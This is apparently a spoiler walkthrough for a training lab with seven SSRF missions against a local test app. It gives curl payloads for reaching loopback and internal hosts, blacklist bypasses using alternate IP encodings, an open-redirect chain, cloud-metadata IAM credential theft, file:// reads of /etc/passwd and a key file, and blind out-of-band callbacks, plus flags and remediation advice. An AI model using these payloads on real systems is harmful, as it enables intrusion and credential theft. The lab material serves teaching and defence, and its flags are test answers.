# Lab 02 — Full Walkthrough (SPOILERS)

Complete solution for all seven SSRF missions. Target: `http://127.0.0.1:8088`.
Commands use the Docker hostnames (`internal-admin`, `metadata.internal`,
`cdn.vaultline.local`, `collaborator`); in no-Docker mode they resolve the same.
`-G --data-urlencode` lets curl encode the payload for you.

---

## 0. Recon

Four tools all fetch a URL server-side:

| Tool | Param | Sink |
|---|---|---|
| Webhook Tester `/fetch.php` | `url` (GET) | `file_get_contents($url)` — http/https/**file** |
| Link Preview `/preview.php` | `url` (GET) | `curl`, with a **blacklist** |
| Logo Import `/import.php` | `url` (GET) | `curl` + **whitelist** + **follows redirects** |
| Uptime Monitor `/monitor.php` | `url` (POST) | `curl`, **response discarded** (blind) |

A normal request behaves like a URL fetcher:
```bash
curl -s 'http://127.0.0.1:8088/fetch.php?url=https://example.com/'
```

---

## M1 — SSRF against the local server → `flag1`

`/admin.php` returns 403 to you (it only trusts `REMOTE_ADDR == 127.0.0.1`). Make
the server request it — then the request *originates from 127.0.0.1*:

```bash
curl -s -G 'http://127.0.0.1:8088/fetch.php' --data-urlencode 'url=http://127.0.0.1/admin.php'
```
> In Docker the app is on port 80 inside the container, so `http://127.0.0.1/admin.php`.

**`AWPL{ssrf_l00pb4ck_t0_l0c4l_4dm1n}`** — and it hints at `/metrics.php` (used in M3).

---

## M2 — SSRF against another back-end → `flag2`

`internal-admin` is on the VPC but never published. Reach it through the server:
```bash
curl -s -G 'http://127.0.0.1:8088/fetch.php' --data-urlencode 'url=http://internal-admin:8080/'
```
**`AWPL{ssrf_r34ch3d_1nt3rn4l_b4ck3nd}`**

Network sweep (Johan's "scan the internal network"): internal hosts live in
`10.31.0.0/24` — try `http://10.31.0.10:8080/`, `http://10.31.0.20/`, etc.

---

## M3 — Blacklist filter bypass → `flag3`

`/preview.php` blocks the strings `localhost` / `127.0.0.1`. The loopback-only
`/metrics.php` holds the flag. Reach 127.0.0.1 **without those strings**:

```bash
# decimal form of 127.0.0.1
curl -s -G 'http://127.0.0.1:8088/preview.php' --data-urlencode 'url=http://2130706433/metrics.php'
# short form
curl -s -G 'http://127.0.0.1:8088/preview.php' --data-urlencode 'url=http://127.1/metrics.php'
# 0.0.0.0 also routes to local on Linux
curl -s -G 'http://127.0.0.1:8088/preview.php' --data-urlencode 'url=http://0.0.0.0/metrics.php'
```
> Add `:80` is implicit in Docker; in the local php-test the port was `:8080`.

**`AWPL{bl4ckl1st_byp4ss3d_w1th_d3c1m4l_1p}`**

Why it works: the blacklist is a textual match, but `curl`/the OS resolver accept
`127.1`, `2130706433` (32-bit int), `0x7f.0.0.1` (hex), `0177.0.0.1` (octal) and
`0.0.0.0` — all reaching 127.0.0.1.

---

## M4 — Whitelist bypass via open redirect → `flag4`

`/import.php` accepts only `host == cdn.vaultline.local` — but it follows
redirects, and `cdn.vaultline.local/go.php?next=` is an open redirect. Chain them
to reach `internal-admin:8080/vault`:

```bash
curl -s -G 'http://127.0.0.1:8088/import.php' \
  --data-urlencode 'url=http://cdn.vaultline.local/go.php?next=http://internal-admin:8080/vault'
```
The whitelist sees `cdn.vaultline.local` (passes); `go.php` returns `302 Location:
http://internal-admin:8080/vault`; curl follows it server-side.

**`AWPL{wh1t3l1st_byp4ss_v14_0p3n_r3d1r3ct}`**

Note on `@` tricks: `http://cdn.vaultline.local@internal-admin:8080/` does **not**
bypass this particular whitelist, because `parse_url` reads the host as
`internal-admin` (what's after `@`). Substring-based whitelists *would* fall for
it — worth testing to see the difference.

---

## M5 — Cloud metadata / IMDS → `flag5`

The instance can read its own metadata service. Johan's slide: AWS exposes it at
`http://169.254.169.254/latest/meta-data/`. Here the same tree is at
`metadata.internal`. Steal the IAM credentials:

```bash
curl -s -G 'http://127.0.0.1:8088/fetch.php' \
  --data-urlencode 'url=http://metadata.internal/latest/meta-data/iam/security-credentials/vaultline-role'
```
You get JSON with `AccessKeyId` / `SecretAccessKey` / `Token` (fake) and:

**`AWPL{cl0ud_m3t4d4t4_1md5_cr3ds_st0l3n}`**

Enumerate the tree first:
`.../latest/meta-data/` → `.../iam/security-credentials/` → role name → creds.

**Mitigation (IMDSv2):** real AWS now needs a `PUT` to get an
`X-aws-ec2-metadata-token`, then that header on the GET. SSRF usually can't set
headers or use PUT, so IMDSv2 blocks this exact attack.

---

## M6 — `file://` local file read → `flag6`

`file_get_contents` honours non-HTTP schemes. Read a secret off disk:
```bash
curl -s -G 'http://127.0.0.1:8088/fetch.php' --data-urlencode 'url=file:///opt/vaultline/secret.key'
curl -s -G 'http://127.0.0.1:8088/fetch.php' --data-urlencode 'url=file:///etc/passwd'
```
**`AWPL{f1l3_sch3m3_r34ds_l0c4l_s3cr3ts}`** (Johan's slide leaked an RSA key the same way.)

---

## M7 — Blind SSRF, out-of-band → `flag7`

`/monitor.php` fetches your URL but shows nothing. Prove it ran by forcing a
callback to the collaborator:

```bash
curl -s 'http://127.0.0.1:8088/monitor.php' --data-urlencode 'url=http://collaborator:9001/pinged'
docker compose logs collaborator | tail -3
```
The callback log shows the monitor's request — **including its User-Agent**, which
the server leaks:
```
[...] GET /pinged  ua="Vaultline-Monitor/1.0 (health-token: AWPL{bl1nd_ssrf_00b_c4llb4ck_c0nf1rm3d})"
```
**`AWPL{bl1nd_ssrf_00b_c4llb4ck_c0nf1rm3d}`**

Lesson: with blind SSRF you can't read the response, but an out-of-band
interaction (DNS/HTTP callback to a host you control — interactsh, Burp
Collaborator, Beeceptor, `nip.io`) proves execution and can leak what the server
discloses about itself. Time-based probing (`...:9001` vs a dead port) also
distinguishes open/closed internal ports.

---

## Remediation (all missions at once)

Compare `app/fetch.php` (vulnerable) with `fixed/fetch.php` (hardened):

```php
// VULNERABLE
$body = file_get_contents($_GET['url']);           // any scheme, any host, follows redirects

// FIXED (defense in depth)
if (!in_array($scheme, ['http','https']))  reject;  // kills file://, gopher://
if (!resolves_to_safe_public_host($host))  reject;  // post-DNS block of private/loopback/169.254
curl ... CURLOPT_FOLLOWLOCATION => false;           // kills open-redirect pivots
// best: also allow-list known partner domains
```

Checklist of fixes:
- Allow-list **schemes** (http/https only).
- Resolve the host and block **private / loopback / link-local (169.254) / reserved** IPs — and re-check **after every redirect** (DNS-rebinding safe).
- **Don't follow redirects** to untrusted locations.
- Prefer an **allow-list of destination hosts** over any blacklist.
- Lock down the metadata service (**IMDSv2**), and don't run internal services with implicit trust in the VPC.
